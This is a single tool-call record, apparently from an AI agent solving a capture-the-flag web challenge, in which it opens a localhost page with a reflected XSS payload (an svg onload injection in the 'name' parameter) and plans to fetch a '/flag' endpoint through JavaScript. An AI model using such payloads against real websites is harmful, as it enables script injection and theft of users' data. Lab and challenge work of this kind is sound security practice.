# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 打开含XSS payload的页面并通过JS eval执行fetch(/flag)提取内容","directly_call_identifier":"open_xss_payload_and_fetch_flag","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":20,"url":"http://127.0.0.1:32809/page?name=%22%3E%3Csvg/onload=alert(/XSS/)%3E"},"next_movements":[{"id":"dom_xss_source_analysis","op":"done"}]}
```

